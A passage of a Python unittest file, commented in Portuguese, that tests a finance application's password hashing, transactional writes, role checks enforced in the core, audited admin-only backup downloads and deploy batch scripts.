        self.addCleanup(shutil.rmtree, self.tmp)
        self.con = banco.conectar(self.tmp / "t.db")
        banco.inicializar(self.con)
        us.criar_primeiro_administrador(self.con, "admin.fin", "Adm", "SenhaForte2026", via_script=True)

    def tearDown(self):
        self.con.close()

    def test_parametros_novos(self):
        from core import usuarios as us
        h = us.gerar_hash("SenhaForte2026")
        self.assertTrue(h.startswith(f"scrypt${2 ** 17}$8$1$"))
        self.assertFalse(us.precisa_refazer_hash(h))

    def test_hash_antigo_refeito_no_login(self):
        import base64, hashlib, secrets
        from core import usuarios as us
        sal = secrets.token_bytes(16)
        antigo = "scrypt${}$8$1${}${}".format(2 ** 14, base64.b64encode(sal).decode(), base64.b64encode(
            hashlib.scrypt(b"SenhaForte2026", salt=sal, n=2 ** 14, r=8, p=1, dklen=64)).decode())
        self.con.execute("UPDATE usuarios SET senha_hash = ? WHERE login = 'admin.fin'", (antigo,))
        self.assertTrue(us.precisa_refazer_hash(antigo))
        self.assertTrue(us.autenticar(self.con, "admin.fin", "SenhaForte2026").ok)   # hash antigo ainda vale
        novo = self.con.execute("SELECT senha_hash FROM usuarios WHERE login='admin.fin'").fetchone()[0]
        self.assertNotEqual(novo, antigo)
        self.assertFalse(us.precisa_refazer_hash(novo))
        self.assertTrue(us.autenticar(self.con, "admin.fin", "SenhaForte2026").ok)
        # senha errada não refaz nada
        self.con.execute("UPDATE usuarios SET senha_hash = ? WHERE login = 'admin.fin'", (antigo,))
        self.assertFalse(us.autenticar(self.con, "admin.fin", "Errada2026xyz").ok)
        self.assertEqual(self.con.execute("SELECT senha_hash FROM usuarios WHERE login='admin.fin'").fetchone()[0], antigo)

    def test_hash_adulterado_com_custo_absurdo_e_recusado(self):
        from core import usuarios as us
        self.assertFalse(us.conferir_senha("x", "scrypt${}$8$1$AAAA$AAAA".format(2 ** 24)))

    def test_minimo_12(self):
        from core import usuarios as us
        self.assertEqual(us.SENHA_MIN, 12)
        self.assertTrue(us.validar_senha("Senha123456"))          # 11 caracteres
        self.assertFalse(us.validar_senha("Senha1234567"))        # 12
        t = us.gerar_senha_temporaria()
        self.assertGreaterEqual(len(t), 12)
        self.assertFalse(us.validar_senha(t))


class TestB8GravacoesEmTransacao(unittest.TestCase):
    """B8: toda gravação de usuários acontece dentro de transacao() (BEGIN IMMEDIATE e, em rede,
    a trava do arquivo). Confere pelo rastro de comandos do SQLite."""

    def setUp(self):
        import shutil
        from core import banco
        from core import usuarios as us
        self.tmp = Path(tempfile.mkdtemp())
        self.addCleanup(shutil.rmtree, self.tmp)
        self.con = banco.conectar(self.tmp / "t.db")
        banco.inicializar(self.con)
        us.criar_primeiro_administrador(self.con, "admin.fin", "Adm", "SenhaForte2026", via_script=True)
        us.criar(self.con, "oper", "Op", "operador", "SenhaForte2026", "admin.fin", trocar_senha=False)
        self.cmds = []
        self.con.set_trace_callback(self.cmds.append)

    def tearDown(self):
        self.con.set_trace_callback(None)
        self.con.close()

    def _todas_gravacoes_em_transacao(self):
        dentro = False
        gravou = False
        for c in self.cmds:
            cu = c.strip().upper()
            if cu.startswith("BEGIN"):
                dentro = True
            elif cu.startswith(("COMMIT", "ROLLBACK")):
                dentro = False
            elif cu.startswith(("INSERT", "UPDATE", "DELETE")):
                gravou = True
                self.assertTrue(dentro, f"gravação fora de transação: {c}")
        self.assertTrue(gravou)

    def test_login_certo_errado_e_inexistente(self):
        from core import usuarios as us
        us.autenticar(self.con, "oper", "SenhaForte2026")
        us.autenticar(self.con, "oper", "Errada2026xyz")
        us.autenticar(self.con, "ninguem", "Errada2026xyz")
        us.autenticar(self.con, "ninguem2", "Errada2026xyz")
        self._todas_gravacoes_em_transacao()

    def test_troca_alteracao_e_redefinicao(self):
        from core import usuarios as us
        us.trocar_senha(self.con, "oper", "SenhaForte2026", "OutraSenha2026")
        us.alterar(self.con, "oper", "admin.fin", nome="Operador")
        us.redefinir_senha(self.con, "oper", "admin.fin")
        self._todas_gravacoes_em_transacao()

    def test_ultimo_admin_reconferido(self):
        from core import usuarios as us
        with self.assertRaises(us.ErroUsuario):
            us.alterar(self.con, "admin.fin", "oper", perfil="operador")
        self.assertEqual(us.buscar(self.con, "admin.fin").perfil, "administrador")


class TestB9AutorizacaoNoCore(unittest.TestCase):
    """B9: funções que mudam regras, usuários ou dados conferem o perfil no core,
    não só na tela (um script ou tela nova sem o if continua protegido)."""

    def setUp(self):
        import shutil
        from core import banco, classificacao
        from core import usuarios as us
        from core.importacao import analisar_arquivo, confirmar_importacao
        from tests.test_importacao import REFERENCIA
        self.tmp = Path(tempfile.mkdtemp())
        self.addCleanup(shutil.rmtree, self.tmp)
        self.db = self.tmp / "t.db"
        self.con = banco.conectar(self.db)
        banco.inicializar(self.con)
        classificacao.semear_regras(self.con)
        us.criar_primeiro_administrador(self.con, "admin.fin", "Adm", "SenhaForte2026", via_script=True)
        us.criar(self.con, "oper", "Op", "operador", "SenhaForte2026", "admin.fin", trocar_senha=False)
        us.criar(self.con, "diretor", "Dir", "consulta", "SenhaForte2026", "admin.fin", trocar_senha=False)
        us.criar(self.con, "ex.adm", "Ex", "administrador", "SenhaForte2026", "admin.fin", trocar_senha=False)
        us.alterar(self.con, "ex.adm", "admin.fin", ativo=False)
        self.imp = confirmar_importacao(self.con, analisar_arquivo(REFERENCIA), "2026-11-09").importacao_id

    def tearDown(self):
        self.con.close()

    def _acoes(self, quem):
        from core import classificacao
        from core import usuarios as us
        from core.importacao import excluir_importacao
        from core.indicadores import definir_status_excluidos
        regras = [dict(r) for r in self.con.execute(
            "SELECT campo, operador, valor, categoria, prioridade, ativa FROM regras_classificacao")]
        return {
            "criar usuário": lambda: us.criar(self.con, "novo.x", "N", "operador", "SenhaForte2026", quem),
            "alterar usuário": lambda: us.alterar(self.con, "oper", quem, nome="Mudou"),
            "redefinir senha": lambda: us.redefinir_senha(self.con, "oper", quem),
            "salvar regras": lambda: classificacao.salvar_regras(self.con, regras, quem),
            "salvar receitas": lambda: classificacao.salvar_grupos(self.con, {"BuscaTestamento": "CENSEC"}, quem),
            "regra de inclusão": lambda: definir_status_excluidos(self.con, ["Cancelado"], quem),
            "excluir importação": lambda: excluir_importacao(self.con, self.imp, quem, self.db, self.tmp / "bk"),
        }

    def test_operador_consulta_desativado_e_inexistente_sao_barrados(self):
        from core.usuarios import ErroUsuario, SemPermissao
        auditoria_antes = self.con.execute("SELECT COUNT(*) FROM auditoria").fetchone()[0]
        for quem in ("oper", "diretor", "ex.adm", "ninguem", None):
            for nome, f in self._acoes(quem).items():
                with self.assertRaises(SemPermissao, msg=f"{quem}: {nome}"):
                    f()
        self.assertTrue(issubclass(SemPermissao, ErroUsuario))   # a tela mostra a mensagem
        self.assertEqual(self.con.execute("SELECT COUNT(*) FROM auditoria").fetchone()[0], auditoria_antes)
        self.assertEqual(self.con.execute("SELECT COUNT(*) FROM transacoes").fetchone()[0], 203)

    def test_administrador_ativo_consegue(self):
        for nome, f in self._acoes("admin.fin").items():
            f()
        self.assertEqual(self.con.execute("SELECT COUNT(*) FROM transacoes").fetchone()[0], 0)


class TestB10DownloadBackup(unittest.TestCase):
    """B10: download do backup só por administrador, registrado na auditoria e desligável."""

    def setUp(self):
        import shutil
        from core import banco
        from core import usuarios as us
        self.tmp = Path(tempfile.mkdtemp())
        self.addCleanup(shutil.rmtree, self.tmp)
        self.con = banco.conectar(self.tmp / "t.db")
        banco.inicializar(self.con)
        us.criar_primeiro_administrador(self.con, "admin.fin", "Adm", "SenhaForte2026", via_script=True)
        us.criar(self.con, "oper", "Op", "operador", "SenhaForte2026", "admin.fin", trocar_senha=False)

    def tearDown(self):
        self.con.close()

    def test_registra_e_so_admin(self):
        from core import restauracao
        from core.usuarios import SemPermissao
        restauracao.registrar_download(self.con, "admin.fin", self.tmp / "bk" / "backup_x.db")
        r = self.con.execute("SELECT usuario, detalhes FROM auditoria WHERE acao='backup_baixado'").fetchall()
        self.assertEqual([tuple(x) for x in r], [("admin.fin", "backup_x.db")])
        with self.assertRaises(SemPermissao):
            restauracao.registrar_download(self.con, "oper", "backup_x.db")

    def test_pode_desligar(self):
        from core import restauracao
        with mock.patch.dict(os.environ, {"CLOUD_FINANCE_DOWNLOAD_BACKUP": "0"}):
            self.assertFalse(restauracao.download_permitido())
        with mock.patch.dict(os.environ, {}, clear=False):
            os.environ.pop("CLOUD_FINANCE_DOWNLOAD_BACKUP", None)
            self.assertTrue(restauracao.download_permitido())

    def test_tela_usa_o_registro(self):
        s = (Path(__file__).resolve().parent.parent / "ui" / "configuracoes.py").read_text(encoding="utf-8")
        self.assertIn("on_click=restauracao.registrar_download", s)
        self.assertIn("restauracao.download_permitido()", s)


class TestPastaDeRedeSeguranca(unittest.TestCase):
    """A2 e B3 na pasta de rede: atalho para criar o administrador e pasta de log criada."""

    def test_montar_pasta(self):
        raiz = Path(__file__).resolve().parent.parent / "deploy" / "pasta_rede"
        s = (raiz / "Montar pasta do sistema.bat").read_text(encoding="ascii")
        self.assertIn('mkdir "%DESTINO%\\logs"', s)
        self.assertIn("Criar administrador.bat", s)
        c = (raiz / "Criar administrador.bat").read_bytes()
        c.decode("ascii")                       # cmd.exe: só ASCII
        self.assertIn(b"\r\n", c)
        self.assertIn(b"criar_admin.py", c)
